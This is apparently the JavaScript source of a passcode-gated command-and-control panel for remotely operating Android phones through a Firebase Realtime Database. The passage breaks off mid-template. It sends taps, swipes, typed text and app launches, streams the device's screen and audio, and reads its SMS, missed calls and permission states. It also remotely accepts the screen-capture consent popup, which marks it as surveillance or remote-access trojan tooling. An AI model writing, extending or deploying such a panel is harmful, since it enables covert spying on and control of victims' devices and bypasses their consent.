async function deleteCommandEntry(commandId) {
  if (!state.activeUid || !commandId) return;
  const cmdKey = resolveCollectionKey(state.rawUidNode, ['commands', 'command', 'cmd'], 'commands');
  const path = devicePath(state.activeUid, `${cmdKey}/${commandId}`);
  try {
    await remove(ref(getRtdb(), path));
  } catch (err) {
    handleRtdbError(err, OperationType.DELETE, path);
    showErrorBanner(err.message);
  }
}

async function clearAllCommands() {
  if (!state.activeUid) return;
  const cmdKey = resolveCollectionKey(state.rawUidNode, ['commands', 'command', 'cmd'], 'commands');
  const path = devicePath(state.activeUid, cmdKey);
  try {
    await remove(ref(getRtdb(), path));
    showPhoneToast('Command Queue Cleared', `/${path}`);
  } catch (err) {
    handleRtdbError(err, OperationType.DELETE, path);
    showErrorBanner(err.message);
  }
}

async function sendScreenTapControl({
  action = 'tap',
  x = 0,
  y = 0,
  xPercent = 0,
  yPercent = 0,
  startX = 0,
  startY = 0,
  endX = 0,
  endY = 0,
  startXPercent = 0,
  startYPercent = 0,
  endXPercent = 0,
  endYPercent = 0,
  durationMs = 220,
  width = 1080,
  height = 2400,
  key = '',
  text = '',
}) {
  if (!state.activeUid) return;
  const rtdb = getRtdb();
  const controlKey = resolveCollectionKey(state.rawUidNode, ['screenControl', 'screen_control', 'control'], 'screenControl');
  const controlPath = devicePath(state.activeUid, controlKey);
  const cmdKey = resolveCollectionKey(state.rawUidNode, ['commands', 'command', 'cmd'], 'commands');
  const cmdPath = devicePath(state.activeUid, cmdKey);
  const now = Date.now();
  const safeDurationMs = Math.max(100, Math.min(600, Math.round(Number(durationMs) || 220)));
  const safeText = cleanText(text, 500);
  if (action === 'text' && !safeText) return;

  const controlPayload =
    action === 'swipe'
      ? {
          action: 'SWIPE',
          startX: Math.round(startX),
          startY: Math.round(startY),
          endX: Math.round(endX),
          endY: Math.round(endY),
          durationMs: safeDurationMs,
          width: Math.round(width),
          height: Math.round(height),
          status: 'pending',
          timestamp: now,
        }
      : action === 'key'
        ? {
            action: 'KEY',
            key: cleanText(key, 32).toUpperCase(),
            status: 'pending',
            timestamp: now,
          }
        : action === 'text'
          ? {
              action: 'TEXT',
              text: safeText,
              status: 'pending',
              timestamp: now,
            }
          : {
              action: 'TAP',
              x: Math.round(x),
              y: Math.round(y),
              xPercent: Number(Number(xPercent).toFixed(4)),
              yPercent: Number(Number(yPercent).toFixed(4)),
              width: Math.round(width),
              height: Math.round(height),
              status: 'pending',
              timestamp: now,
            };

  const commandName =
    action === 'swipe'
      ? 'SWIPE'
      : action === 'key'
        ? `KEY_${cleanText(key, 32).toUpperCase()}`
        : action === 'text'
          ? 'INPUT_TEXT'
          : 'TAP';

  if (action === 'tap') {
    state.swipeTrail = null;
    state.lastTapMarker = {
      x: controlPayload.x,
      y: controlPayload.y,
      xPercent: controlPayload.xPercent,
      yPercent: controlPayload.yPercent,
      pressed: false,
      at: now,
    };
    renderTapDotLayer(state.lastTapMarker);
    scheduleClearScreenOverlay(210);
    showPhoneToast(
      'Tap Sent',
      `(${controlPayload.x}, ${controlPayload.y}) · ${Math.round(controlPayload.xPercent * 100)}%, ${Math.round(controlPayload.yPercent * 100)}%`
    );
  } else if (action === 'swipe') {
    state.lastTapMarker = null;
    state.swipeTrail = {
      startXPercent: Number(Number(startXPercent).toFixed(4)),
      startYPercent: Number(Number(startYPercent).toFixed(4)),
      endXPercent: Number(Number(endXPercent).toFixed(4)),
      endYPercent: Number(Number(endYPercent).toFixed(4)),
      startX: controlPayload.startX,
      startY: controlPayload.startY,
      endX: controlPayload.endX,
      endY: controlPayload.endY,
      active: false,
      at: now,
    };
    renderSwipeTrailLayer(state.swipeTrail);
    scheduleClearScreenOverlay(210);
    showPhoneToast(
      'Swipe Sent',
      `(${controlPayload.startX},${controlPayload.startY}) → (${controlPayload.endX},${controlPayload.endY})`
    );
  } else if (action === 'text') {
    showPhoneToast('Screen Msg Sent', safeText);
  } else {
    showPhoneToast('Screen Key Sent', commandName);
  }

  try {
    await Promise.all([
      set(ref(rtdb, controlPath), controlPayload),
      pushCommandCapped(cmdKey, cmdPath, {
        command: commandName,
        target: 'screen',
        ...controlPayload,
        payload: JSON.stringify(controlPayload),
        timestampLabel: formatNowLabel(),
        createdAt: now,
      }),
    ]);
  } catch (err) {
    handleRtdbError(err, OperationType.WRITE, controlPath);
    showErrorBanner(err.message);
  }
}

async function sendGlobalActionCommand(cmd, label = '') {
  if (!state.activeUid) return;
  const safeCmd = cleanText(cmd, 64).toUpperCase().replace(/\s+/g, '_');
  if (!safeCmd) return;

  const rtdb = getRtdb();
  const controlKey = resolveCollectionKey(state.rawUidNode, ['screenControl', 'screen_control', 'control'], 'screenControl');
  const controlPath = devicePath(state.activeUid, controlKey);
  const cmdKey = resolveCollectionKey(state.rawUidNode, ['commands', 'command', 'cmd'], 'commands');
  const cmdPath = devicePath(state.activeUid, cmdKey);
  const now = Date.now();

  const controlPayload = {
    action: 'KEY',
    key: safeCmd,
    status: 'pending',
    timestamp: now,
  };

  showPhoneToast(label ? `${label} Sent` : 'Key Sent', `KEY · ${safeCmd} → /${controlPath}`);

  try {
    await Promise.all([
      set(ref(rtdb, controlPath), controlPayload),
      pushCommandCapped(cmdKey, cmdPath, {
        command: safeCmd,
        target: 'screen',
        ...controlPayload,
        payload: JSON.stringify(controlPayload),
        timestampLabel: formatNowLabel(),
        createdAt: now,
      }),
    ]);
  } catch (err) {
    handleRtdbError(err, OperationType.WRITE, cmdPath);
    showErrorBanner(err.message);
  }
}

function getEffectiveCastState() {
  const streaming = Boolean(state.screenData?.streaming);
  const ctrlAction = String(state.screenControl?.action || '').toUpperCase();
  const permState = state.permissions?.screenCapture || 'unknown';
  const permDenied = !streaming && permState === 'denied' && state.castStep !== 'allowed';
  const allowed =
    streaming ||
    (permState === 'granted' && state.castStep !== 'stopped') ||
    state.castStep === 'allowed' ||
    state.castStep === 'started' ||
    ctrlAction === 'ALLOW_PERMISSION' ||
    ctrlAction === 'START_CAST';
  const started = streaming || state.castStep === 'started';
  const stopped = !streaming && state.castStep === 'stopped';
  return { streaming, allowed, started, stopped, permDenied };
}

function permChipClass(permState) {
  if (permState === 'granted') return 'bg-emerald-500/15 border-emerald-500/40 text-emerald-300';
  if (permState === 'denied') return 'bg-rose-500/15 border-rose-500/40 text-rose-300';
  return 'bg-[#0b0e16] border-slate-700 text-slate-400';
}

function permStatusText(permState) {
  if (permState === 'granted') return 'OK';
  if (permState === 'denied') return 'DENIED';
  return '—';
}

function buildLiveScreenPermStripHtml() {
  const perms = state.permissions;
  const castState = perms?.screenCapture || 'unknown';
  const accState = perms?.accessibility || 'unknown';
  const ovlState = perms?.overlay || 'unknown';
  const summary = perms ? `${perms.grantedCount}/${perms.totalCount}` : '0/0';
  return `
    <span class="px-1.5 py-0.5 rounded border ${permChipClass(castState)}">Cast:${permStatusText(castState)}</span>
    <span class="px-1.5 py-0.5 rounded border ${permChipClass(accState)}">Access:${permStatusText(accState)}</span>
    <span class="px-1.5 py-0.5 rounded border ${permChipClass(ovlState)}">Overlay:${permStatusText(ovlState)}</span>
    <button type="button" data-nav="settings" class="ml-auto text-sky-300 hover:text-sky-200 underline decoration-dotted cursor-pointer shrink-0">Perms ${esc(summary)}</button>
  `;
}

function updateCastFlowButtonsDom() {
  const { streaming, allowed, started, stopped, permDenied } = getEffectiveCastState();
  const allowBtn = document.getElementById('btn-cast-allow');
  const startBtn = document.getElementById('btn-cast-start');
  const stopBtn = document.getElementById('btn-cast-stop');
  const badge = document.getElementById('remote-screen-live-badge');
  const permStrip = document.getElementById('remote-screen-perm-strip');

  if (allowBtn) {
    allowBtn.className = `py-1.5 px-2 text-[10px] sm:text-[11px] font-mono-tabular font-semibold border rounded-lg cursor-pointer transition-colors ${
      allowed
        ? 'bg-blue-600/25 border-blue-400/60 text-sky-200'
        : permDenied
          ? 'bg-rose-500/15 border-rose-400/50 text-rose-200 hover:bg-rose-500/25'
          : 'bg-[#111520] border-blue-500/35 text-sky-300 hover:bg-blue-600/15'
    }`;
    allowBtn.textContent = allowed ? '✓ 1. Allow' : permDenied ? '! 1. Allow' : '1. Allow';
  }

  if (startBtn) {
    startBtn.className = `py-1.5 px-2 text-[10px] sm:text-[11px] font-mono-tabular font-semibold border rounded-lg cursor-pointer transition-colors ${
      started
        ? 'bg-emerald-500/25 border-emerald-400/70 text-emerald-200'
        : 'bg-[#111520] border-emerald-500/35 text-emerald-300 hover:bg-emerald-500/15'
    }`;
    startBtn.textContent = streaming ? '● 2. Live' : started ? '▶ 2. Starting' : '2. Start';
  }

  if (stopBtn) {
    stopBtn.className = `py-1.5 px-2 text-[10px] sm:text-[11px] font-mono-tabular font-semibold border rounded-lg cursor-pointer transition-colors ${
      stopped
        ? 'bg-rose-500/25 border-rose-400/70 text-rose-200'
        : 'bg-[#111520] border-rose-500/35 text-rose-300 hover:bg-rose-500/15'
    }`;
    stopBtn.textContent = stopped ? '■ 3. Stopped' : '3. Stop';
  }

  if (badge) {
    badge.textContent = streaming ? 'LIVE' : permDenied ? 'DENIED' : allowed ? 'ALLOWED' : 'IDLE';
    badge.className = `px-1.5 py-0.5 text-[9px] sm:text-[10px] font-mono-tabular font-semibold rounded-md border ${
      streaming
        ? 'bg-emerald-500/20 border-emerald-400/50 text-emerald-300'
        : permDenied
          ? 'bg-rose-500/15 border-rose-400/50 text-rose-300'
          : allowed
            ? 'bg-blue-600/20 border-blue-400/45 text-sky-300'
            : 'bg-[#111520] border-slate-700 text-slate-400'
    }`;
  }

  if (permStrip) {
    permStrip.innerHTML = buildLiveScreenPermStripHtml();
  }
}

function syncScreenFrameInputsDom() {
  if (state.screenFrameConfigDirty) return;
  const delayInput = document.getElementById('input-screen-delay-ms');
  const qualInput = document.getElementById('input-screen-quality');
  const activeEl = document.activeElement;
  if (delayInput && activeEl !== delayInput) {
    delayInput.value = String(state.screenFrameDelayMs);
  }
  if (qualInput && activeEl !== qualInput) {
    qualInput.value = String(state.screenImageQuality);
  }
}

async function sendCastStepCommand(step) {
  if (!state.activeUid) return;
  const rtdb = getRtdb();
  const controlKey = resolveCollectionKey(state.rawUidNode, ['screenControl', 'screen_control', 'control'], 'screenControl');
  const controlPath = devicePath(state.activeUid, controlKey);
  const cmdKey = resolveCollectionKey(state.rawUidNode, ['commands', 'command', 'cmd'], 'commands');
  const cmdPath = devicePath(state.activeUid, cmdKey);
  const now = Date.now();

  let commandName = 'ALLOW_SCREEN_PERMISSION';
  let controlPayload = {
    action: 'ALLOW_PERMISSION',
    allow: true,
    status: 'pending',
    timestamp: now,
  };
  let toastTitle = 'Allow Popup Sent';

  if (step === 'start') {
    const delayInput = document.getElementById('input-screen-delay-ms');
    const qualInput = document.getElementById('input-screen-quality');
    const safeDelayMs = clampFrameDelayMs(delayInput?.value ?? state.screenFrameDelayMs);
    const safeQuality = clampImageQuality(qualInput?.value ?? state.screenImageQuality);
    state.screenFrameDelayMs = safeDelayMs;
    state.screenImageQuality = safeQuality;
    state.screenFrameConfigDirty = false;
    if (delayInput) delayInput.value = String(safeDelayMs);
    if (qualInput) qualInput.value = String(safeQuality);

    commandName = 'START_SCREEN_STREAM';
    controlPayload = {
      action: 'START_CAST',
      frameDelayMs: safeDelayMs,
      delayMs: safeDelayMs,
      imageQuality: safeQuality,
      quality: safeQuality,
      status: 'pending',
      timestamp: now,
    };
    state.castStep = 'started';
    toastTitle = 'Cast Start Sent';
    if (state.soundEnabled) {
      unlockScreenAudioContext(true);
    }
  } else if (step === 'stop') {
    commandName = 'STOP_SCREEN_STREAM';
    controlPayload = {
      action: 'STOP_CAST',
      status: 'pending',
      timestamp: now,
    };
    state.castStep = 'stopped';
    toastTitle = 'Cast Stop Sent';
    stopAudioPlayback();
  } else {
    state.castStep = 'allowed';
  }

  updateCastFlowButtonsDom();
  showPhoneToast(toastTitle, `${commandName} → /${cmdPath}`);

  try {
    await Promise.all([
      set(ref(rtdb, controlPath), controlPayload),
      pushCommandCapped(cmdKey, cmdPath, {
        command: commandName,
        target: 'screen',
        ...controlPayload,
        payload: JSON.stringify(controlPayload),
        timestampLabel: formatNowLabel(),
        createdAt: now,
      }),
    ]);
  } catch (err) {
    handleRtdbError(err, OperationType.WRITE, cmdPath);
    showErrorBanner(err.message);
  }
}

async function sendScreenFrameConfig({ delayMs, quality }) {
  if (!state.activeUid) return;
  const safeDelayMs = clampFrameDelayMs(delayMs);
  const safeQuality = clampImageQuality(quality);

  state.screenFrameDelayMs = safeDelayMs;
  state.screenImageQuality = safeQuality;
  state.screenFrameConfigDirty = false;
  syncScreenFrameInputsDom();

  const rtdb = getRtdb();
  const controlKey = resolveCollectionKey(state.rawUidNode, ['screenControl', 'screen_control', 'control'], 'screenControl');
  const controlPath = devicePath(state.activeUid, controlKey);
  const cmdKey = resolveCollectionKey(state.rawUidNode, ['commands', 'command', 'cmd'], 'commands');
  const cmdPath = devicePath(state.activeUid, cmdKey);
  const now = Date.now();

  const controlPayload = {
    action: 'SET_SCREEN_CONFIG',
    frameDelayMs: safeDelayMs,
    delayMs: safeDelayMs,
    imageQuality: safeQuality,
    quality: safeQuality,
    status: 'pending',
    timestamp: now,
  };

  showPhoneToast('Frame Config Sent', `${safeDelayMs}ms · ${safeQuality}% quality`);

  try {
    await Promise.all([
      set(ref(rtdb, controlPath), controlPayload),
      pushCommandCapped(cmdKey, cmdPath, {
        command: 'SET_SCREEN_CONFIG',
        target: 'screen',
        ...controlPayload,
        payload: JSON.stringify({
          frameDelayMs: safeDelayMs,
          delayMs: safeDelayMs,
          imageQuality: safeQuality,
          quality: safeQuality,
        }),
        timestampLabel: formatNowLabel(),
        createdAt: now,
      }),
    ]);
  } catch (err) {
    handleRtdbError(err, OperationType.WRITE, cmdPath);
    showErrorBanner(err.message);
  }
}

async function sendAppLaunchRequest({ appName = '', packageName = '', appId = '' }) {
  if (!state.activeUid) return;
  const safePkg = cleanText(packageName, 160);
  const safeName = cleanText(appName, 80) || safePkg || 'App';
  if (!safePkg && !safeName) return;

  const rtdb = getRtdb();
  const controlKey = resolveCollectionKey(state.rawUidNode, ['screenControl', 'screen_control', 'control'], 'screenControl');
  const controlPath = devicePath(state.activeUid, controlKey);
  const cmdKey = resolveCollectionKey(state.rawUidNode, ['commands', 'command', 'cmd'], 'commands');
  const cmdPath = devicePath(state.activeUid, cmdKey);
  const now = Date.now();

  const controlPayload = {
    action: 'LAUNCH_APP',
    packageName: safePkg,
    appName: safeName,
    ...(appId ? { appId: cleanText(appId, 64) } : {}),
    status: 'pending',
    timestamp: now,
  };

  showPhoneToast('App Launch Sent', safePkg ? `${safeName} (${safePkg})` : safeName);

  try {
    await Promise.all([
      set(ref(rtdb, controlPath), controlPayload),
      pushCommandCapped(cmdKey, cmdPath, {
        command: 'LAUNCH_APP',
        target: 'apps',
        ...controlPayload,
        payload: JSON.stringify(controlPayload),
        timestampLabel: formatNowLabel(),
        createdAt: now,
      }),
    ]);
  } catch (err) {
    handleRtdbError(err, OperationType.WRITE, cmdPath);
    showErrorBanner(err.message);
  }
}

// --- Navigation Inside Phone Emulator ---
function navigateTo(nextScreen) {
  if (!state.activeUid) return;
  if (state.screen !== nextScreen) {
    state.screenHistory.push(state.screen);
    if (state.screenHistory.length > 15) state.screenHistory.shift();
  }
  if (state.screen === 'screen' && nextScreen !== 'screen') {
    stopAudioPlayback();
  }
  state.screen = nextScreen;
  state.shadeOpen = false;
  renderPhoneStatusBarAndShade();
  renderPhoneScreen();
  if (nextScreen === 'screen' && state.soundEnabled) {
    unlockScreenAudioContext(true);
    processInternalAudioSnapshot(getEffectiveAudioMap());
  }
}

function goBack() {
  if (state.shadeOpen) {
    state.shadeOpen = false;
    renderPhoneStatusBarAndShade();
    return;
  }
  if (state.screen === 'messages' && state.activeThreadPhone) {
    state.activeThreadPhone = null;
    renderPhoneScreen();
    return;
  }
  const prev = state.screenHistory.pop();
  const nextScreen = prev || 'home';
  if (state.screen === 'screen' && nextScreen !== 'screen') {
    stopAudioPlayback();
  }
  state.screen = nextScreen;
  renderPhoneScreen();
  if (nextScreen === 'screen' && state.soundEnabled) {
    unlockScreenAudioContext(true);
    processInternalAudioSnapshot(getEffectiveAudioMap());
  }
}

// --- Rendering & Passcode Gate ---
function renderViewStage() {
  const lockView = document.getElementById('app-lock-view');
  const mainShell = document.getElementById('app-main-shell');
  const header = document.getElementById('top-app-header');
  const dirView = document.getElementById('uid-directory-view');
  const emuView = document.getElementById('emulator-workspace-view');
  const unlocked = Boolean(state.unlocked);
  const hasActive = Boolean(state.activeUid);

  if (lockView) lockView.classList.toggle('hidden', unlocked);
  if (mainShell) mainShell.classList.toggle('hidden', !unlocked);
  if (header) header.classList.toggle('hidden', !unlocked || hasActive);
  if (dirView) dirView.classList.toggle('hidden', !unlocked || hasActive);
  if (emuView) emuView.classList.toggle('hidden', !unlocked || !hasActive);
  document.body.classList.toggle('overflow-hidden', unlocked && hasActive);
}

function attemptUnlockApp(rawPasscode) {
  const value = String(rawPasscode ?? '').trim();
  const input = document.getElementById('input-app-password');
  const errorEl = document.getElementById('app-lock-error');

  if (value === APP_PASSCODE) {
    state.unlocked = true;
    if (errorEl) errorEl.classList.add('hidden');
    if (input) input.value = '';
    renderViewStage();
    bootRtdbDirectory();
    return true;
  }

  if (errorEl) errorEl.classList.remove('hidden');
  if (input) {
    input.value = '';
    input.focus();
  }
  return false;
}

function lockAppSession() {
  clearRootListener();
  returnToUidList();
  state.unlocked = false;
  state.devices = [];
  state.confirmDeleteUid = '';
  state.deletingUid = '';
  state.loadingDevices = false;
  state.rtdbError = '';
  const input = document.getElementById('input-app-password');
  const errorEl = document.getElementById('app-lock-error');
  if (errorEl) errorEl.classList.add('hidden');
  if (input) input.value = '';
  renderViewStage();
  if (input) input.focus();
}

async function deleteDeviceFromRtdb(uid) {
  if (!uid || state.deletingUid) return;
  state.deletingUid = uid;
  state.confirmDeleteUid = '';
  renderDeviceUidList();

  const path = devicePath(uid);
  try {
    await remove(ref(getRtdb(), path));
    await remove(ref(getRtdb(), `InternalAudio/${uid}`)).catch(() => {});
    state.devices = state.devices.filter((d) => d.id !== uid);
    if (state.activeUid === uid) {
      clearDeviceListener();
      state.activeUid = '';
      renderViewStage();
    }
  } catch (err) {
    handleRtdbError(err, OperationType.DELETE, path);
    showGlobalError(`Device delete failed (${path}): ${err?.message || err}`);
  } finally {
    state.deletingUid = '';
    renderDeviceUidList();
  }
}

function renderDeviceUidList() {
  const listEl = document.getElementById('device-uid-list');
  if (!listEl) return;

  if (state.loadingDevices) {
    const pct = Math.max(0, Math.min(100, Math.round(state.directoryLoadPercent || 0)));
    listEl.innerHTML = `
      <div class="p-5 space-y-3">
        <div class="flex items-center justify-between gap-3 text-sm">
          <span id="directory-load-label" class="text-slate-300 font-medium">${esc(state.directoryLoadLabel || 'Loading device list...')}</span>
          <span id="directory-load-percent" class="font-mono-tabular font-bold text-sky-400">${pct}%</span>
        </div>
        <div class="w-full h-2 rounded-full bg-[#111520] border border-slate-800/90 overflow-hidden">
          <div id="directory-load-bar" class="h-full bg-blue-500 transition-all duration-150" style="width:${pct}%"></div>
        </div>
      </div>
    `;
    return;
  }

  if (state.rtdbError) {
    listEl.innerHTML = `
      <div class="p-5 text-sm text-rose-300 space-y-1.5">
        <p class="font-semibold">Unable to read Realtime Database root</p>
        <p class="text-xs font-mono-tabular text-rose-200/80">${esc(state.rtdbError)}</p>
      </div>
    `;
    return;
  }

  if (state.devices.length === 0) {
    listEl.innerHTML = `
      <div class="p-5 text-sm text-slate-400">
        No device UIDs found in Realtime Database.
      </div>
    `;
    return;
  }

  listEl.innerHTML = state.devices
    .map((d) => {
      const isDeleting = state.deletingUid === d.id;
      const isConfirming = state.confirmDeleteUid === d.id;
      return `
        <div class="w-full px-4 sm:px-5 py-3.5 flex items-center justify-between gap-2.5 sm:gap-3 bg-[#0b0e16] hover:bg-[#151a28] transition-colors">
          <button
            type="button"
            data-select-uid="${esc(d.id)}"
            ${isDeleting ? 'disabled' : ''}
            class="flex-1 min-w-0 text-left flex items-center justify-between gap-3 cursor-pointer disabled:opacity-50"
          >
            <div class="min-w-0">
              <p class="text-sm font-semibold text-white truncate">${esc(d.deviceName || d.id)}</p>
              <p class="text-xs font-mono-tabular text-slate-400 truncate mt-0.5">
                <span class="text-sky-400">UID: ${esc(d.id)}</span> · /${esc(devicePath(d.id))}
              </p>
            </div>
            <span class="px-3 py-1.5 text-xs font-semibold text-sky-300 bg-blue-600/20 border border-blue-500/35 rounded-xl shrink-0">
              Open →
            </span>
          </button>
          ${
            isDeleting
              ? `<span class="px-3 py-1.5 text-xs font-mono-tabular text-rose-300 bg-rose-500/10 border border-rose-500/30 rounded-xl shrink-0">Deleting...</span>`
              : isConfirming
                ? `
                  <div class="flex items-center gap-1.5 shrink-0">
                    <button
                      type="button"
                      data-confirm-delete-uid="${esc(d.id)}"
                      class="px-2.5 py-1.5 text-xs font-semibold text-white bg-rose-600 hover:bg-rose-500 rounded-xl cursor-pointer"
                    >
                      Confirm
                    </button>
                    <button
                      type="button"
                      data-cancel-delete-uid="${esc(d.id)}"
                      class="px-2.5 py-1.5 text-xs font-medium text-slate-300 bg-[#111520] hover:bg-slate-800 border border-slate-700 rounded-xl cursor-pointer"
                    >
                      Cancel
                    </button>
                  </div>
                `
                : `
                  <button
                    type="button"
                    data-delete-uid="${esc(d.id)}"
                    title="Delete ${esc(d.deviceName || d.id)}"
                    class="px-2.5 py-1.5 text-xs font-semibold text-rose-300 bg-rose-500/10 hover:bg-rose-500/20 border border-rose-500/35 rounded-xl shrink-0 cursor-pointer"
                  >
                    Delete
                  </button>
                `
          }
        </div>
      `;
    })
    .join('');
}

function renderPhoneStatusBarAndShade() {
  const status = state.status;
  const deviceName = status?.deviceName || state.activeUid || 'Device';
  const battery = status ? Math.round(Number(status.batteryLevel) || 0) : 0;
  const charging = Boolean(status?.isCharging);
  const net = status?.networkType || '5G';
  const signal = status ? Math.max(0, Math.min(4, Math.round(Number(status.signalStrength) || 0))) : 4;

  const sbMini = document.getElementById('sb-device-mini');
  const sbNet = document.getElementById('sb-network');
  const sbSignal = document.getElementById('sb-signal-bars');
  const sbBatt = document.getElementById('sb-battery');

  if (sbMini) sbMini.textContent = deviceName;
  if (sbNet) sbNet.textContent = net;
  if (sbSignal) {
    sbSignal.innerHTML = [1, 2, 3, 4]
      .map((bar) => {
        const active = net !== 'Offline' && bar <= signal;
        const h = 4 + bar * 2;
        return `<span style="width:2.5px;height:${h}px;border-radius:1px;background:${active ? '#38bdf8' : 'rgba(148,163,184,0.25)'}"></span>`;
      })
      .join('');
  }
  if (sbBatt) {
    const battColor = charging ? 'text-emerald-400' : battery <= 15 ? 'text-rose-400' : battery <= 30 ? 'text-amber-400' : 'text-slate-200';
    sbBatt.className = `inline-flex items-center gap-1 text-[11px] font-mono-tabular ${battColor}`;
    sbBatt.textContent = status ? `${charging ? '⚡' : ''}${battery}%` : '—';
  }

  const shadeEl = document.getElementById('phone-quick-shade');
  if (shadeEl) {
    shadeEl.classList.toggle('open', state.shadeOpen);
    shadeEl.classList.toggle('closed', !state.shadeOpen);
  }
  const shadeDev = document.getElementById('shade-device-name');
  const shadeUid = document.getElementById('shade-uid-label');
  const shadeNotifs = document.getElementById('shade-notifications');

  if (shadeDev) shadeDev.textContent = deviceName;
  if (shadeUid) shadeUid.textContent = state.activeUid ? `/${devicePath(state.activeUid, 'status')}` : 'uid: none';

  if (shadeNotifs) {
    const unreadMsgs = state.messages.filter((m) => m.unread);
    const missedCalls = state.calllog.filter((c) => c.type === 'missed');
    const perms = state.permissions;
    const items = [];
    if (perms && perms.deniedCount > 0) {
      items.push(`<button type="button" data-nav="settings" class="w-full text-left p-2.5 rounded-xl bg-[#111520] border border-rose-500/35 hover:border-rose-400/60 cursor-pointer"><p class="font-medium text-rose-300 truncate">${perms.deniedCount} Permission${perms.deniedCount > 1 ? 's' : ''} Denied</p><p class="text-slate-400 font-mono-tabular mt-0.5">${perms.grantedCount}/${perms.totalCount} Granted · Tap to review</p></button>`);
    }
    if (unreadMsgs[0]) {
      items.push(`<div class="p-2.5 rounded-xl bg-[#111520] border border-slate-800"><p class="font-medium text-white truncate">SMS · ${esc(unreadMsgs[0].senderName)}</p><p class="text-slate-400 truncate mt-0.5">${esc(unreadMsgs[0].body)}</p></div>`);
    }
    if (missedCalls[0]) {
      items.push(`<div class="p-2.5 rounded-xl bg-[#111520] border border-slate-800"><p class="font-medium text-white truncate">Missed Call · ${esc(missedCalls[0].name)}</p><p class="text-slate-400 font-mono-tabular mt-0.5">${esc(missedCalls[0].phoneNumber)} · ${esc(missedCalls[0].timestampLabel)}</p></div>`);
    }
    if (items.length === 0) {
      items.push(`<p class="text-slate-500">No unread notifications.</p>`);
    }
    shadeNotifs.innerHTML = items.join('');
  }
}

function getAppGlyph(name) {
  const n = (name || '').toLowerCase();
  if (n.includes('phone')) return { bg: 'bg-emerald-500/15 border border-emerald-500/35 text-emerald-300', label: 'PH' };
  if (n.includes('messag')) return { bg: 'bg-blue-600/20 border border-blue-500/35 text-sky-300', label: 'MS' };
  if (n.includes('contact')) return { bg: 'bg-indigo-500/20 border border-indigo-400/35 text-indigo-300', label: 'CT' };
  if (n.includes('screen') || n.includes('mirror')) return { bg: 'bg-blue-600/25 border border-blue-400/45 text-sky-200', label: 'SC' };
  if (n.includes('command') || n.includes('cmd')) return { bg: 'bg-slate-800 border border-slate-700 text-slate-200', label: 'CM' };
  return { bg: 'bg-[#171c2b] border border-slate-700/80 text-slate-200', label: (name || 'AP').slice(0, 2).toUpperCase() };
}

function renderHomeScreen() {
  if (!state.status) {
    return `
      <div class="h-full flex flex-col items-center justify-center p-6 text-center">
        <p class="text-sm font-semibold text-white">Connecting to device...</p>
        <p class="text-xs font-mono-tabular text-slate-400 mt-1.5">${esc(devicePath(state.activeUid, 'status'))}</p>
      </div>
    `;
  }

  const status = state.status;
  const deviceName = status.deviceName || state.activeUid;
  const batt = Math.round(Number(status.batteryLevel) || 0);
  const chargingLabel = status.isCharging ? 'Charging' : 'Battery';
  const unreadCount = state.messages.filter((m) => m.unread).length;
  const latestCall = state.calllog[0];
  const latestMsg = state.messages[0];
  const enabledApps = state.apps.filter((a) => a.enabled);
  const perms = state.permissions;
  const granted = perms?.grantedCount ?? 0;
  const denied = perms?.deniedCount ?? 0;
  const total = perms?.totalCount ?? 0;
  const keyPerms = (perms?.items || []).slice(0, 5);

  return `
    <div class="min-h-full flex flex-col p-4 gap-3">
      <div class="p-4 rounded-2xl bg-[#111520] border border-slate-800/80">
        <div class="flex items-start justify-between gap-2">
          <div class="min-w-0">
            <div class="flex items-center gap-2">
              <span class="w-2 h-2 rounded-full ${status.online ? 'bg-emerald-400' : 'bg-slate-500'}"></span>
              <p class="text-xs font-medium text-slate-400">${status.online ? 'Online' : 'Offline'} · ${esc(status.networkType)}</p>
            </div>
            <p class="text-base font-bold text-white truncate mt-1">${esc(deviceName)}</p>
            <p class="text-[11px] font-mono-tabular text-slate-400 truncate mt-0.5">${esc(devicePath(state.activeUid, 'status'))}</p>
          </div>
          <div class="text-right shrink-0">
            <p class="text-2xl font-bold font-mono-tabular ${status.isCharging ? 'text-emerald-400' : batt <= 20 ? 'text-amber-400' : 'text-sky-300'}">${batt}%</p>
            <p class="text-[10px] font-medium text-slate-400">${esc(chargingLabel)}</p>
          </div>
        </div>
        <div class="mt-3 w-full h-1.5 rounded-full bg-[#090b10] overflow-hidden">
          <div class="h-full ${status.isCharging ? 'bg-emerald-400' : batt <= 20 ? 'bg-amber-500' : 'bg-blue-500'}" style="width:${Math.max(2, Math.min(100, batt))}%"></div>
        </div>
      </div>

      <button
        type="button"
        data-nav="screen"
        class="w-full p-3.5 rounded-2xl bg-[#111520] border border-blue-500/35 text-left hover:border-blue-400/65 transition-colors cursor-pointer flex items-center justify-between gap-3"
      >
        <div class="min-w-0">
          <p class="text-xs font-semibold text-sky-400">Live Screen &amp; Audio</p>
          <p class="text-sm font-bold text-white truncate mt-0.5">Remote Control</p>
          <p class="text-[11px] font-mono-tabular text-slate-400 truncate mt-0.5">
            ${state.screenData?.imageSrc ? `${state.screenData.width}×${state.screenData.height} · Stream ready` : `Ready at ${devicePath(state.activeUid, 'screen')}`}
          </p>
        </div>
        <span class="px-3 py-1.5 text-xs font-semibold bg-blue-600 hover:bg-blue-500 text-white rounded-xl shrink-0">
          Open →
        </span>
      </button>

      <div class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 space-y-2.5">
        <div class="flex items-center justify-between gap-2">
          <div class="min-w-0">
            <p class="text-[11px] font-medium text-slate-400">Permissions &amp; System</p>
            <p class="text-xs font-semibold text-white truncate mt-0.5">
              ${granted}/${total} Granted${denied > 0 ? ` · <span class="text-rose-400">${denied} Denied</span>` : ''}
            </p>
          </div>
          <div class="flex items-center gap-1.5 shrink-0">
            <button
              type="button"
              data-send-upload-cmd="UPLOAD_PERMISSIONS"
              data-upload-target="permissions"
              class="px-2.5 py-1 text-[11px] font-medium bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer"
              title="Refresh permissions from device"
            >
              ↻ Sync
            </button>
            <button
              type="button"
              data-nav="settings"
              class="px-2.5 py-1 text-[11px] font-medium bg-[#0b0e16] border border-slate-700 text-slate-200 hover:border-slate-500 rounded-lg cursor-pointer"
            >
              Details →
            </button>
          </div>
        </div>
        <div class="flex flex-wrap gap-1.5">
          ${keyPerms
            .map(
              (p) => `
              <span
                class="inline-flex items-center gap-1 px-2 py-0.5 rounded-md border text-[10px] font-mono-tabular ${permChipClass(p.state)}"
              >
                <span class="w-1.5 h-1.5 rounded-full ${
